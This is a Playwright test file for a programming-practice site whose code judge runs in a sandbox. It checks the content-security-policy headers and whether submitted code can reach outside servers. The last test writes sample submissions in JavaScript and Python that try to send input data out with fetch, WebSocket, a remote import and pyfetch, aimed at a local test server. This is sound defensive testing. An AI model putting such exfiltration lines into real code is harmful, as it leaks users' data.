import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { expect, test } from '@playwright/test'
import { openLab, PROBLEM, run, write } from './lab.ts'

test('pages are strict, only the judge may evaluate code', async ({ page, request }) => {
  const policy = async (url: string) => (await request.get(url)).headers()['content-security-policy'] ?? ''
  const worker = page.waitForRequest(/\/judge\//)
  await openLab(page, 'JavaScript')
  await page.getByRole('button', { name: '執行', exact: true }).click()

  const page_ = await policy(PROBLEM)
  expect(page_).toContain("script-src 'self';")
  expect(page_).toContain("frame-ancestors 'none'")
  expect(page_).not.toContain('unsafe-eval')
  // 兩條規則疊在一起時會用逗號接起來，判題的 Worker 就會被頁面的規則擋住
  const judge = await policy((await worker).url())
  expect(judge).toBe("default-src 'none'; script-src 'self' 'unsafe-eval'; connect-src 'self'")
})

test('no page breaks its own policy', async ({ page }) => {
  const problems: string[] = []
  page.on('console', (message) => { if (message.type() === 'error') problems.push(message.text()) })
  page.on('pageerror', (error) => { problems.push(String(error)) })
  for (const path of ['/zh-TW/', '/zh-TW/course/why-complexity/']) await page.goto(path)
  await openLab(page, 'Python')
  await run(page, '答案正確，但是太慢')
  expect(problems).toEqual([])
})

test('submitted code cannot reach another server', async ({ page }) => {
  let hits = 0
  const other = createServer((_, response) => {
    hits++
    response.setHeader('access-control-allow-origin', '*')
    response.end('ok')
  }).listen(0, '127.0.0.1')
  await new Promise((resolve) => { other.once('listening', resolve) })
  const url = `http://127.0.0.1:${(other.address() as AddressInfo).port}/`
  expect(await (await fetch(url)).text()).toBe('ok')
  hits = 0

  await openLab(page, 'JavaScript')
  await write(page, `function pairSum(nums) {
  fetch('${url}?secret=' + nums).catch(() => {})
  try { new WebSocket('${url.replace('http', 'ws')}') } catch {}
  import('${url}x.js').catch(() => {})
  const wait = Date.now() + 500
  while (Date.now() < wait);
  return [0, 1]
}`)
  await run(page, '第 1 筆測資答案不對')
  await page.getByRole('radio', { name: 'Python' }).check({ force: true })
  await write(page, `import asyncio
from pyodide.http import pyfetch

def pair_sum(nums, target):
    asyncio.ensure_future(pyfetch("${url}"))
    return [0, 1]`)
  await run(page, '第 1 筆測資答案不對')
  await page.waitForTimeout(1000)
  other.close()
  expect(hits).toBe(0)
})
